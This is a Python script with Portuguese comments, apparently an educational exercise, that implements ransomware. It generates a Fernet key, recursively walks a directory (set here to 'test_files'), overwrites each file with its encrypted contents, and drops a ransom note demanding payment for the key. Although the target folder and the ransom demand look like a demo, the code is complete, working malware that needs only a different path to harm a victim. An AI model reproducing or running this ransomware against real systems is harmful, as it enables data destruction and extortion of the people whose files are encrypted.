#0. Importar bibliotecas
#   - cryptography.fernet: Biblioteca para criptografia simétrica
#   - Fernet: Classe para criptografia simétrica
#   - os: Biblioteca para manipulação de arquivos e diretórios

from cryptography.fernet import Fernet
import os

#1. Gerar chave de criptografia
#   - A função gera uma chave de criptografia simétrica usando o método Fernet.generate_key()
def gerar_chave():
    chave = Fernet.generate_key() 
    with open("chave.key", "wb") as chave_file:
        chave_file.write(chave)


#2. Carregar a chave salva
#   - A função carrega a chave de criptografia salva no arquivo "chave.key"
def carregar_chave():
    return open("chave.key", "rb").read()


#3. Criptografar um unico arquivo
#   - A função criptografa um arquivo usando a chave de criptografia fornecida
#   - Ela lê o conteúdo do arquivo, criptografa os dados e sobrescreve o arquivo com os dados criptografados
def criptografar_arquivo(arquivo, chave):
    f = Fernet(chave)
    with open (arquivo, "rb") as file:
        dados = file.read()
    dados_encriptados = f.encrypt(dados)
    with open (arquivo, "wb") as file:
        file.write(dados_encriptados)

#4. Encontrar arquivos para criptografar
#   - A função percorre o diretório especificado e retorna uma lista de arquivos que não são o próprio script ou arquivos com a extensão ".key"
#   - Ela utiliza a função os.walk() para percorrer recursivamente os diretórios e subdiretórios
#   - A função retorna uma lista de caminhos completos dos arquivos encontrados
def encontrar_arquivos(diretorio):
    lista = []
    for raiz, _, arquivos in os.walk(diretorio):
        for nome in arquivos:
            caminho = os.path.join(raiz, nome)
            if nome != "ransoware.py" and not nome.endswith(".key"):
                lista.append(caminho)
        return lista

#5. Mensagem de resgate
def criar_mensagem_resgate():
    with open("LEIA ISSO.txt", "w") as f:
        f.write("Seus arquivos foram criptografados!")
        f.write("Envie um lanche para o endereço X e envie o comprovante")
        f.write("Depois disso, enviaremos a chave para você recuperar seus dados")

#6. Execução principal
#  - A função principal executa as etapas do ransomware: gerar chave, carregar chave, encontrar arquivos, criptografar arquivos e criar mensagem de resgate
def main():
    gerar_chave()
    chave = carregar_chave()
    arquivos = encontrar_arquivos("test_files")
    for arquivo in arquivos:
            criptografar_arquivo(arquivo, chave)
    criar_mensagem_resgate()
    print("Ransoware executado! Arquivos criptografados!")

#7. Execução do script
if __name__ == "__main__":
    main()
